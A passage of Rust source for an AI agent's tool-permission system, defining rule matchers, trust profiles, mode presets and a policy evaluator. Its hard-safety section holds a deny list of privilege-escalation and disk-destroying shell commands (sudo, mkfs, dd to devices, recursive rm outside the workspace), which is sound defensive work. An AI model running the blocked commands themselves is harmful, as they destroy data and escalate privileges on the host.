//! Scoped tool permission model, glob/command matching, presets, and policy evaluator.

use std::fmt;

use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use uuid::Uuid;

/// Runtime outcome of evaluating a tool invocation against a [`PermissionPolicy`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PermissionDecision {
    Allow,
    Ask,
    Deny,
}

impl PermissionDecision {
    /// Combines two decisions using strictest-wins semantics (`Deny > Ask > Allow`).
    pub fn strictest(self, other: Self) -> Self {
        match (self, other) {
            (Self::Deny, _) | (_, Self::Deny) => Self::Deny,
            (Self::Ask, _) | (_, Self::Ask) => Self::Ask,
            (Self::Allow, Self::Allow) => Self::Allow,
        }
    }
}

/// Lifetime/persistence scope of a permission rule or grant.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PermissionScopeLevel {
    Global,
    Workspace,
    Session,
    Once,
}

/// Actions governed under the `file` / filesystem permission domain.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FileAction {
    Read,
    Write,
    Edit,
    Delete,
    Move,
    List,
    Search,
}

impl FileAction {
    pub fn is_read_only(self) -> bool {
        matches!(self, Self::Read | Self::List | Self::Search)
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Read => "read",
            Self::Write => "write",
            Self::Edit => "edit",
            Self::Delete => "delete",
            Self::Move => "move",
            Self::List => "list",
            Self::Search => "search",
        }
    }
}

/// Actions governed under the `git` permission domain.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum GitAction {
    Status,
    Diff,
    Show,
    Log,
    Blame,
    Commit,
    Push,
    CreatePr,
}

impl GitAction {
    pub fn is_read_only(self) -> bool {
        matches!(
            self,
            Self::Status | Self::Diff | Self::Show | Self::Log | Self::Blame
        )
    }

    pub fn is_remote(self) -> bool {
        matches!(self, Self::Push | Self::CreatePr)
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Status => "status",
            Self::Diff => "diff",
            Self::Show => "show",
            Self::Log => "log",
            Self::Blame => "blame",
            Self::Commit => "commit",
            Self::Push => "push",
            Self::CreatePr => "create_pr",
        }
    }
}

/// Actions governed under the `web` permission domain.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum WebAction {
    Search,
    Fetch,
}

impl WebAction {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Search => "search",
            Self::Fetch => "fetch",
        }
    }
}

/// Actions governed under the `memory` permission domain.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MemoryAction {
    Recall,
    Save,
    Delete,
}

impl MemoryAction {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Recall => "recall",
            Self::Save => "save",
            Self::Delete => "delete",
        }
    }
}

/// Actions governed under the `orchestration` permission domain.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum OrchestrationAction {
    Status,
    Delegate,
    ManageGoal,
}

impl OrchestrationAction {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Status => "status",
            Self::Delegate => "delegate",
            Self::ManageGoal => "manage_goal",
        }
    }
}

/// Structured, serializable matcher for a scoped permission rule.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum PermissionMatcher {
    /// Matches file operations (`actions` empty = any file action; `glob` = workspace-relative glob).
    File {
        #[serde(default)]
        actions: Vec<FileAction>,
        glob: String,
    },
    /// Matches a single parsed shell command segment (e.g. `"cargo test *"`, `"git status"`).
    Shell { pattern: String },
    /// Matches git operations (`actions` empty = any git action; optional remote/branch glob).
    Git {
        #[serde(default)]
        actions: Vec<GitAction>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        target_glob: Option<String>,
    },
    /// Matches outbound web operations (`actions` empty = any; optional host/domain glob).
    Web {
        #[serde(default)]
        actions: Vec<WebAction>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        domain_glob: Option<String>,
    },
    /// Matches MCP server tools (`server` and `tool_glob` support `*` wildcards).
    Mcp { server: String, tool_glob: String },
    /// Matches SQLite workspace memory operations (`actions` empty = any; optional legacy `scope` kept for backwards-compatible deserialization).
    Memory {
        #[serde(default)]
        actions: Vec<MemoryAction>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        scope: Option<String>,
    },
    /// Matches Symphony orchestration operations (`actions` empty = any).
    Orchestration {
        #[serde(default)]
        actions: Vec<OrchestrationAction>,
    },
    /// Catch-all matcher for simple named tools (e.g. `"load_skill"`, `"compact_context"`).
    Tool { name: String },
}

impl fmt::Display for PermissionMatcher {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::File { actions, glob } => {
                if actions.is_empty() {
                    write!(f, "file(*: {glob})")
                } else {
                    let list = actions
                        .iter()
                        .map(|a| a.as_str())
                        .collect::<Vec<_>>()
                        .join(",");
                    write!(f, "file({list}: {glob})")
                }
            }
            Self::Shell { pattern } => write!(f, "shell({pattern})"),
            Self::Git {
                actions,
                target_glob,
            } => {
                let list = if actions.is_empty() {
                    "*".to_string()
                } else {
                    actions
                        .iter()
                        .map(|a| a.as_str())
                        .collect::<Vec<_>>()
                        .join(",")
                };
                if let Some(target) = target_glob {
                    write!(f, "git({list}: {target})")
                } else {
                    write!(f, "git({list})")
                }
            }
            Self::Web {
                actions,
                domain_glob,
            } => {
                let list = if actions.is_empty() {
                    "*".to_string()
                } else {
                    actions
                        .iter()
                        .map(|a| a.as_str())
                        .collect::<Vec<_>>()
                        .join(",")
                };
                if let Some(domain) = domain_glob {
                    write!(f, "web({list}: {domain})")
                } else {
                    write!(f, "web({list})")
                }
            }
            Self::Mcp { server, tool_glob } => write!(f, "mcp({server}:{tool_glob})"),
            Self::Memory { actions, scope } => {
                let list = if actions.is_empty() {
                    "*".to_string()
                } else {
                    actions
                        .iter()
                        .map(|a| a.as_str())
                        .collect::<Vec<_>>()
                        .join(",")
                };
                if let Some(sc) = scope {
                    write!(f, "memory({list}: {sc})")
                } else {
                    write!(f, "memory({list})")
                }
            }
            Self::Orchestration { actions } => {
                let list = if actions.is_empty() {
                    "*".to_string()
                } else {
                    actions
                        .iter()
                        .map(|a| a.as_str())
                        .collect::<Vec<_>>()
                        .join(",")
                };
                write!(f, "orchestration({list})")
            }
            Self::Tool { name } => write!(f, "tool({name})"),
        }
    }
}

impl PermissionMatcher {
    /// Returns `true` if this matcher matches the given single [`ToolInvocation`].
    pub fn matches(&self, inv: &ToolInvocation) -> bool {
        match (self, inv) {
            (Self::File { actions, glob }, ToolInvocation::File { action, path }) => {
                let action_ok = actions.is_empty() || actions.contains(action);
                action_ok && path_glob_matches(glob, &normalize_rel_path_for_match(path))
            }
            (Self::Shell { pattern }, ToolInvocation::ShellSegment { command, .. }) => {
                shell_pattern_matches(pattern, command)
            }
            (
                Self::Git {
                    actions,
                    target_glob,
                },
                ToolInvocation::Git { action, target },
            ) => {
                let action_ok = actions.is_empty() || actions.contains(action);
                if !action_ok {
                    return false;
                }
                match target_glob {
                    None => true,
                    Some(glob) => {
                        let t = target.as_deref().unwrap_or("");
                        wildcard_matches(glob, t)
                    }
                }
            }
            (
                Self::Web {
                    actions,
                    domain_glob,
                },
                ToolInvocation::Web { action, domain },
            ) => {
                let action_ok = actions.is_empty() || actions.contains(action);
                if !action_ok {
                    return false;
                }
                match domain_glob {
                    None => true,
                    Some(glob) => {
                        let d = domain.as_deref().unwrap_or("");
                        wildcard_matches(&glob.to_ascii_lowercase(), &d.to_ascii_lowercase())
                    }
                }
            }
            (
                Self::Mcp { server, tool_glob },
                ToolInvocation::Mcp {
                    server: inv_server,
                    tool: inv_tool,
                },
            ) => wildcard_matches(server, inv_server) && wildcard_matches(tool_glob, inv_tool),
            (
                Self::Memory { actions, scope },
                ToolInvocation::Memory {
                    action,
                    scope: inv_scope,
                },
            ) => {
                let action_ok = actions.is_empty() || actions.contains(action);
                if !action_ok {
                    return false;
                }
                match scope {
                    None => true,
                    Some(expected) => inv_scope.as_deref() == Some(expected.as_str()),
                }
            }
            (Self::Orchestration { actions }, ToolInvocation::Orchestration { action }) => {
                actions.is_empty() || actions.contains(action)
            }
            (Self::Tool { name }, ToolInvocation::Tool { name: inv_name }) => {
                wildcard_matches(name, inv_name)
            }
            _ => false,
        }
    }
}

/// Persisted or in-memory scoped permission rule.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PermissionRule {
    pub id: Uuid,
    pub scope: PermissionScopeLevel,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace_id: Option<Uuid>,
    pub matcher: PermissionMatcher,
    pub decision: PermissionDecision,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    pub created_at: DateTime<Utc>,
    pub updated_at: DateTime<Utc>,
}

/// Input payload for creating or updating a persisted permission rule.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PermissionRuleInput {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub id: Option<Uuid>,
    pub scope: PermissionScopeLevel,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace_id: Option<Uuid>,
    pub matcher: PermissionMatcher,
    pub decision: PermissionDecision,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
}

/// Wire record for syncing a persisted permission rule (including soft-delete tombstones).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PermissionRuleSyncRecord {
    pub id: Uuid,
    pub scope: PermissionScopeLevel,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace_id: Option<Uuid>,
    pub matcher: PermissionMatcher,
    pub decision: PermissionDecision,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    pub created_at: DateTime<Utc>,
    pub updated_at: DateTime<Utc>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub deleted_at: Option<DateTime<Utc>>,
}

/// Wire record for syncing a persisted trust profile (or soft-delete tombstone when cleared).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct TrustProfileSyncRecord {
    pub scope_key: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace_id: Option<Uuid>,
    pub profile: TrustProfile,
    pub updated_at: DateTime<Utc>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub deleted_at: Option<DateTime<Utc>>,
}

/// Compact per-scope (`workspace_id == None` for Global, `Some(id)` for a workspace) digest
/// exchanged during peer announce/sync to detect permission drift.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PermissionSyncDigest {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace_id: Option<Uuid>,
    pub record_count: usize,
    pub latest_updated_at: DateTime<Utc>,
    pub digest_hash: String,
}

/// Self-contained bundle of permission rules and trust profile for either Global
/// (`workspace_id == None`) or a specific workspace (`workspace_id == Some(id)`).
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PermissionSyncBundle {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace_id: Option<Uuid>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace: Option<crate::domain::RegisteredWorkspace>,
    #[serde(default)]
    pub rules: Vec<PermissionRuleSyncRecord>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub trust_profile: Option<TrustProfileSyncRecord>,
}

/// Lifecycle state of an interactive permission approval request.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PermissionApprovalStatus {
    Pending,
    ApprovedOnce,
    ApprovedSession,
    ApprovedWorkspace,
    Denied,
}

/// A persisted pending or resolved approval prompt generated when a tool call evaluates to `Ask`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PermissionApproval {
    pub id: Uuid,
    pub goal_id: Uuid,
    pub call_id: String,
    pub tool_name: String,
    pub arguments: Value,
    pub summary: String,
    pub reason: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub suggested_rule: Option<PermissionMatcher>,
    pub status: PermissionApprovalStatus,
    pub created_at: DateTime<Utc>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub resolved_at: Option<DateTime<Utc>>,
}

/// Input payload for creating a new pending approval request.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PermissionApprovalInput {
    pub call_id: String,
    pub tool_name: String,
    pub arguments: Value,
    pub summary: String,
    pub reason: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub suggested_rule: Option<PermissionMatcher>,
}

/// Structured representation of a single tool invocation (or parsed shell segment) to evaluate.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ToolInvocation {
    File {
        action: FileAction,
        path: String,
    },
    FileMove {
        from_path: String,
        to_path: String,
    },
    ShellSegment {
        command: String,
        write_targets: Vec<String>,
    },
    Git {
        action: GitAction,
        target: Option<String>,
    },
    Web {
        action: WebAction,
        domain: Option<String>,
    },
    Mcp {
        server: String,
        tool: String,
    },
    Memory {
        action: MemoryAction,
        scope: Option<String>,
    },
    Orchestration {
        action: OrchestrationAction,
    },
    Tool {
        name: String,
    },
}

/// Built-in mode/role preset governing default decisions when no explicit user rule matches.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "preset", rename_all = "snake_case")]
pub enum PolicyPreset {
    /// Read-only research & planning mode.
    Plan,
    /// Interactive Agent mode in a workspace.
    Agent,
    /// Autonomous Goal executing in an isolated worktree (pauses on `Ask`).
    AutonomousGoal,
    /// Delegated subagent with optional disjoint file write ownership.
    Subagent {
        allow_writes: bool,
        owned_files: Vec<String>,
    },
}

/// Detailed result of evaluating a [`ToolInvocation`] against a [`PermissionPolicy`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PolicyEvaluation {
    pub decision: PermissionDecision,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub matched_rule_id: Option<Uuid>,
    pub reason: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub suggested_rule: Option<PermissionMatcher>,
}

/// Baseline trust profile governing default `Agent` and `AutonomousGoal` decisions
/// when no explicit user rule matches. Hard Safety invariants and read-only `Plan`
/// mode are never bypassed by a trust profile.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TrustProfile {
    /// Conservative default: prompts on file delete/move, remote git, non-build shell, web, and MCP.
    #[default]
    Strict,
    /// Low-friction local development: auto-allows workspace file delete/move, web search,
    /// and common local dev shell commands; still prompts on remote git, arbitrary shell, web fetch, and MCP.
    StandardDev,
    /// High autonomy inside the workspace: auto-allows workspace files, local shell, web, and MCP;
    /// still prompts on remote git (`push`/`create_pr`) and enforces Hard Safety invariants.
    Trusted,
}

/// Persisted global/workspace trust profile configuration and resolved effective profile.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub struct TrustProfileState {
    pub global_profile: TrustProfile,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace_profile: Option<TrustProfile>,
    pub effective_profile: TrustProfile,
}

/// Active permission policy for an agent turn, combining preset defaults with
/// trust profile, global, workspace, and session rule layers.
#[derive(Debug, Clone)]
pub struct PermissionPolicy {
    pub preset: PolicyPreset,
    pub trust_profile: TrustProfile,
    pub global_rules: Vec<PermissionRule>,
    pub workspace_rules: Vec<PermissionRule>,
    pub session_rules: Vec<PermissionRule>,
    /// When `false` (e.g. non-interactive subagents that cannot prompt directly),
    /// any `Ask` decision is downgraded to `Deny`.
    pub interactive: bool,
}

impl PermissionPolicy {
    pub fn from_preset(preset: PolicyPreset) -> Self {
        let interactive = !matches!(preset, PolicyPreset::Subagent { .. });
        Self {
            preset,
            trust_profile: TrustProfile::Strict,
            global_rules: Vec::new(),
            workspace_rules: Vec::new(),
            session_rules: Vec::new(),
            interactive,
        }
    }

    pub fn with_trust_profile(mut self, trust_profile: TrustProfile) -> Self {
        self.trust_profile = trust_profile;
        self
    }

    pub fn with_rules(
        mut self,
        global_rules: Vec<PermissionRule>,
        workspace_rules: Vec<PermissionRule>,
        session_rules: Vec<PermissionRule>,
    ) -> Self {
        self.global_rules = global_rules;
        self.workspace_rules = workspace_rules;
        self.session_rules = session_rules;
        self
    }

    /// Evaluates a single [`ToolInvocation`] following strict precedence:
    /// 1. Hard safety invariants (non-overridable `Deny`)
    /// 2. Explicit `Deny` rules (Session -> Workspace -> Global)
    /// 3. Explicit `Allow` rules (Session -> Workspace -> Global)
    /// 4. Explicit `Ask` rules (Session -> Workspace -> Global)
    /// 5. Preset default
    /// 6. Non-interactive downgrade (`Ask` -> `Deny` when `interactive == false`)
    pub fn evaluate(&self, invocation: &ToolInvocation) -> PolicyEvaluation {
        // Composite FileMove checks both source (delete/move) and destination (write/move).
        if let ToolInvocation::FileMove { from_path, to_path } = invocation {
            let from_eval = self.evaluate(&ToolInvocation::File {
                action: FileAction::Move,
                path: from_path.clone(),
            });
            let to_eval = self.evaluate(&ToolInvocation::File {
                action: FileAction::Move,
                path: to_path.clone(),
            });
            return combine_evaluations(from_eval, to_eval);
        }

        // 1. Hard safety invariants (cannot be overridden by user rules).
        if let Some(reason) = hard_safety_deny(invocation) {
            return PolicyEvaluation {
                decision: PermissionDecision::Deny,
                matched_rule_id: None,
                reason,
                suggested_rule: None,
            };
        }

        // For ShellSegment, also evaluate any write-redirection targets as File::Write!
        if let ToolInvocation::ShellSegment {
            command,
            write_targets,
        } = invocation
        {
            let mut result = self.evaluate_single_non_composite(invocation);
            for target in write_targets {
                let target_eval = self.evaluate(&ToolInvocation::File {
                    action: FileAction::Write,
                    path: target.clone(),
                });
                if target_eval.decision > result.decision {
                    result = PolicyEvaluation {
                        decision: target_eval.decision,
                        matched_rule_id: target_eval.matched_rule_id,
                        reason: format!(
                            "shell redirection to `{target}` in `{command}`: {}",
                            target_eval.reason
                        ),
                        suggested_rule: target_eval.suggested_rule,
                    };
                }
            }
            return self.finalize_interactive(result);
        }

        let eval = self.evaluate_single_non_composite(invocation);
        self.finalize_interactive(eval)
    }

    fn finalize_interactive(&self, mut eval: PolicyEvaluation) -> PolicyEvaluation {
        if !self.interactive && eval.decision == PermissionDecision::Ask {
            eval.decision = PermissionDecision::Deny;
            eval.reason = format!(
                "{} (denied because this agent cannot prompt interactively)",
                eval.reason
            );
        }
        eval
    }

    fn evaluate_single_non_composite(&self, invocation: &ToolInvocation) -> PolicyEvaluation {
        // Subagent presets are strictly bounded by their preset ceiling: user rules cannot
        // grant a read-only subagent write access or expand owned_files.
        if let PolicyPreset::Subagent { .. } = &self.preset {
            let preset_eval = evaluate_preset(&self.preset, self.trust_profile, invocation);
            if preset_eval.decision == PermissionDecision::Deny {
                return preset_eval;
            }
        }

        // 2. Explicit Deny rules (Session -> Workspace -> Global).
        if let Some(rule) = self.find_matching_rule(invocation, PermissionDecision::Deny) {
            return PolicyEvaluation {
                decision: PermissionDecision::Deny,
                matched_rule_id: Some(rule.id),
                reason: rule
                    .description
                    .clone()
                    .unwrap_or_else(|| format!("denied by rule `{}`", rule.matcher)),
                suggested_rule: None,
            };
        }

        // 3. Explicit Allow rules (Session -> Workspace -> Global).
        if let Some(rule) = self.find_matching_rule(invocation, PermissionDecision::Allow) {
            return PolicyEvaluation {
                decision: PermissionDecision::Allow,
                matched_rule_id: Some(rule.id),
                reason: rule
                    .description
                    .clone()
                    .unwrap_or_else(|| format!("allowed by rule `{}`", rule.matcher)),
                suggested_rule: None,
            };
        }

        // 4. Explicit Ask rules (Session -> Workspace -> Global).
        if let Some(rule) = self.find_matching_rule(invocation, PermissionDecision::Ask) {
            return PolicyEvaluation {
                decision: PermissionDecision::Ask,
                matched_rule_id: Some(rule.id),
                reason: rule
                    .description
                    .clone()
                    .unwrap_or_else(|| format!("requires approval per rule `{}`", rule.matcher)),
                suggested_rule: suggest_grant_rule(invocation),
            };
        }

        // 5. Preset + trust profile default.
        evaluate_preset(&self.preset, self.trust_profile, invocation)
    }

    fn find_matching_rule(
        &self,
        invocation: &ToolInvocation,
        decision: PermissionDecision,
    ) -> Option<&PermissionRule> {
        self.session_rules
            .iter()
            .chain(self.workspace_rules.iter())
            .chain(self.global_rules.iter())
            .find(|r| r.decision == decision && r.matcher.matches(invocation))
    }

    /// Returns `true` if a tool has at least one action that is not unconditionally `Deny`
    /// under this policy, so prompt schemas omit completely forbidden tools.
    pub fn tool_may_be_allowed(&self, tool_name: &str) -> bool {
        match tool_name {
            "manage_goal" => {
                self.evaluate(&ToolInvocation::Orchestration {
                    action: OrchestrationAction::ManageGoal,
                })
                .decision
                    != PermissionDecision::Deny
            }
            "symphony_status" => {
                self.evaluate(&ToolInvocation::Orchestration {
                    action: OrchestrationAction::Status,
                })
                .decision
                    != PermissionDecision::Deny
            }
            "delegate_subtasks" => {
                self.evaluate(&ToolInvocation::Orchestration {
                    action: OrchestrationAction::Delegate,
                })
                .decision
                    != PermissionDecision::Deny
            }
            "file" | "files" | "read_file" | "list_dir" | "find_files" | "grep_search" => true,
            "edit_file" | "write_file" => {
                self.evaluate(&ToolInvocation::File {
                    action: FileAction::Edit,
                    path: "probe.txt".into(),
                })
                .decision
                    != PermissionDecision::Deny
            }
            "git" | "git_read" | "git_commit" | "git_remote" => false,
            "run_shell" => {
                !matches!(self.preset, PolicyPreset::Subagent { .. })
                    && self
                        .evaluate(&ToolInvocation::ShellSegment {
                            command: "ls".into(),
                            write_targets: vec![],
                        })
                        .decision
                        != PermissionDecision::Deny
            }
            "web" => {
                self.evaluate(&ToolInvocation::Web {
                    action: WebAction::Search,
                    domain: None,
                })
                .decision
                    != PermissionDecision::Deny
                    || self
                        .evaluate(&ToolInvocation::Web {
                            action: WebAction::Fetch,
                            domain: Some("example.com".into()),
                        })
                        .decision
                        != PermissionDecision::Deny
            }
            "web_search" => {
                self.evaluate(&ToolInvocation::Web {
                    action: WebAction::Search,
                    domain: None,
                })
                .decision
                    != PermissionDecision::Deny
            }
            "fetch_url" => {
                self.evaluate(&ToolInvocation::Web {
                    action: WebAction::Fetch,
                    domain: Some("example.com".into()),
                })
                .decision
                    != PermissionDecision::Deny
            }
            "memory" | "memories" | "compact_context" | "load_skill" => true,
            other if other.starts_with("mcp__") => {
                let mut parts = other.splitn(3, "__");
                let _ = parts.next();
                let server = parts.next().unwrap_or("");
                let tool = parts.next().unwrap_or("");
                self.evaluate(&ToolInvocation::Mcp {
                    server: server.to_string(),
                    tool: tool.to_string(),
                })
                .decision
                    != PermissionDecision::Deny
            }
            other => {
                self.evaluate(&ToolInvocation::Tool {
                    name: other.to_string(),
                })
                .decision
                    != PermissionDecision::Deny
            }
        }
    }
}

fn combine_evaluations(a: PolicyEvaluation, b: PolicyEvaluation) -> PolicyEvaluation {
    if b.decision > a.decision {
        b
    } else {
        a
    }
}

/// Hard safety invariants that cannot be bypassed by any user rule or preset.
pub fn hard_safety_deny(invocation: &ToolInvocation) -> Option<String> {
    match invocation {
        ToolInvocation::File { action, path } => {
            if let Some(reason) = hard_denied_path(path, !action.is_read_only()) {
                return Some(reason);
            }
            None
        }
        ToolInvocation::Git { .. } => Some(
            "external git operations are disabled by hard sandbox policy; use the `file` tool with action 'diff', 'snapshot', or 'revert' to inspect, checkpoint, or undo edits"
                .into(),
        ),
        ToolInvocation::ShellSegment {
            command,
            write_targets,
        } => {
            if let Some(reason) = hard_denied_shell_segment(command) {
                return Some(reason);
            }
            for target in write_targets {
                if let Some(reason) = hard_denied_path(target, true) {
                    return Some(format!("shell write redirection rejected: {reason}"));
                }
            }
            None
        }
        _ => None,
    }
}

/// Rejects path traversal (`..`), absolute paths, and direct mutations of `.git`/`.symphony`.
pub fn hard_denied_path(raw_path: &str, is_mutating: bool) -> Option<String> {
    let trimmed = raw_path.trim();
    if trimmed.is_empty() {
        return None;
    }
    if trimmed == "/dev/null" {
        return None;
    }
    if trimmed.starts_with('/') || trimmed.starts_with('~') {
        return Some(format!(
            "absolute or home path `{trimmed}` escapes workspace confinement"
        ));
    }
    // Windows drive prefix check (e.g. C:\...)
    let bytes = trimmed.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        return Some(format!(
            "drive-qualified path `{trimmed}` escapes workspace confinement"
        ));
    }
    for seg in trimmed.replace('\\', "/").split('/') {
        if seg == ".." {
            return Some(format!(
                "path `{trimmed}` contains parent traversal `..` outside workspace"
            ));
        }
        if is_mutating && (seg == ".git" || seg == ".symphony") {
            return Some(format!(
                "modifying reserved metadata directory `{seg}` is forbidden"
            ));
        }
    }
    None
}

/// Returns `true` if a shell argument references a path outside the workspace
/// (absolute path, home dir `~`/`$HOME`, drive prefix, or `..` traversal) or,
/// when `is_mutating` is `true`, targets `.git`/`.symphony`.
pub fn shell_arg_escapes_workspace(raw_arg: &str, is_mutating: bool) -> bool {
    let trimmed = raw_arg.trim().trim_matches(|c| c == '\'' || c == '"');
    if trimmed.is_empty() || trimmed == "-" || trimmed == "/dev/null" {
        return false;
    }
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with("$home") || lower.starts_with("${home}") {
        return true;
    }
    if hard_denied_path(trimmed, is_mutating).is_some() {
        return true;
    }
    false
}

/// Checks whether any path-like argument in `args` escapes the workspace.
/// Inspects both bare positional arguments and `--flag=value` forms.
fn any_shell_arg_escapes_workspace(args: &[&str], is_mutating: bool) -> bool {
    for &arg in args {
        if let Some((_, val)) = arg.strip_prefix("--").and_then(|s| s.split_once('=')) {
            if shell_arg_escapes_workspace(val, is_mutating) {
                return true;
            }
            continue;
        }
        if arg.starts_with('-') {
            continue;
        }
        if shell_arg_escapes_workspace(arg, is_mutating) {
            return true;
        }
    }
    false
}

/// Rejects catastrophic privilege-escalation or host-destroying shell commands.
pub fn hard_denied_shell_segment(command: &str) -> Option<String> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return None;
    }
    let lower = trimmed.to_ascii_lowercase();
    let tokens: Vec<&str> = lower.split_whitespace().collect();
    let first = tokens.first().copied().unwrap_or("");

    // Strip path prefix like `/usr/bin/sudo` -> `sudo`
    let bin = first.rsplit('/').next().unwrap_or(first);

    if bin == "git" {
        return Some(
            "shell command `git` is forbidden by hard sandbox policy; use the `file` tool with action 'diff', 'snapshot', or 'revert' to inspect, checkpoint, or undo workspace edits"
                .into(),
        );
    }

    if matches!(
        bin,
        "sudo"
            | "su"
            | "doas"
            | "mkfs"
            | "shutdown"
            | "reboot"
            | "halt"
            | "poweroff"
            | "launchctl"
            | "systemctl"
            | "diskutil"
            | "fdisk"
            | "parted"
    ) || bin.starts_with("mkfs.")
    {
        return Some(format!(
            "shell command `{bin}` is forbidden by hard sandbox policy"
        ));
    }

    if bin == "dd"
        && tokens
            .iter()
            .any(|t| t.starts_with("if=") || t.starts_with("of=/dev/"))
    {
        return Some("raw block-device `dd` command is forbidden by hard sandbox policy".into());
    }

    if bin == "rm" {
        let raw_tokens: Vec<&str> = trimmed.split_whitespace().collect();
        let has_recursive = raw_tokens.iter().skip(1).any(|t| {
            *t == "--recursive"
                || (t.starts_with('-')
                    && !t.starts_with("--")
                    && (t.contains('r') || t.contains('R')))
        });
        let targets_outside_workspace = raw_tokens
            .iter()
            .skip(1)
            .any(|t| !t.starts_with('-') && shell_arg_escapes_workspace(t, true));
        if has_recursive && targets_outside_workspace {
            return Some(
                "destructive recursive `rm` targeting a path outside the workspace is forbidden"
                    .into(),
            );
        }
    }

    None
}

fn evaluate_preset(
    preset: &PolicyPreset,
    trust_profile: TrustProfile,
    invocation: &ToolInvocation,
) -> PolicyEvaluation {
    match preset {
        PolicyPreset::Plan => evaluate_plan_preset(invocation),
        PolicyPreset::Agent | PolicyPreset::AutonomousGoal => {
            evaluate_agent_preset(invocation, trust_profile)
        }
        PolicyPreset::Subagent {
            allow_writes,
            owned_files,
        } => evaluate_subagent_preset(*allow_writes, owned_files, invocation),
    }
}

fn evaluate_plan_preset(invocation: &ToolInvocation) -> PolicyEvaluation {
    match invocation {
        ToolInvocation::File { action, .. } if action.is_read_only() => {
            allow("allowed in Plan mode")
        }
        ToolInvocation::File { action, path } => deny(format!(
            "file {} on `{path}` is not permitted in read-only Plan mode",
            action.as_str()
        )),
        ToolInvocation::Git { .. } => {
            deny("external git operations are disabled by sandbox policy")
        }
        ToolInvocation::ShellSegment {
            command,
            write_targets,
        } => {
            if !write_targets.is_empty() {
                return deny(format!(
                    "shell redirection in `{command}` is not permitted in read-only Plan mode"
                ));
            }
            if is_safe_readonly_shell_command(command) {
                allow("read-only shell inspection allowed in Plan mode")
            } else {
                deny(format!(
                    "shell command `{command}` is not permitted in read-only Plan mode"
                ))
            }
        }
        ToolInvocation::Web { .. } => ask(
            "outbound web access requires approval",
            suggest_grant_rule(invocation),
        ),
        ToolInvocation::Mcp { server, tool } => ask(
            format!("MCP tool `{server}:{tool}` requires approval in Plan mode"),
            suggest_grant_rule(invocation),
        ),
        ToolInvocation::Memory { .. } => allow("workspace memory allowed in Plan mode"),
        ToolInvocation::Orchestration {
            action: OrchestrationAction::Status | OrchestrationAction::Delegate,
        } => allow("read-only orchestration allowed in Plan mode"),
        ToolInvocation::Orchestration {
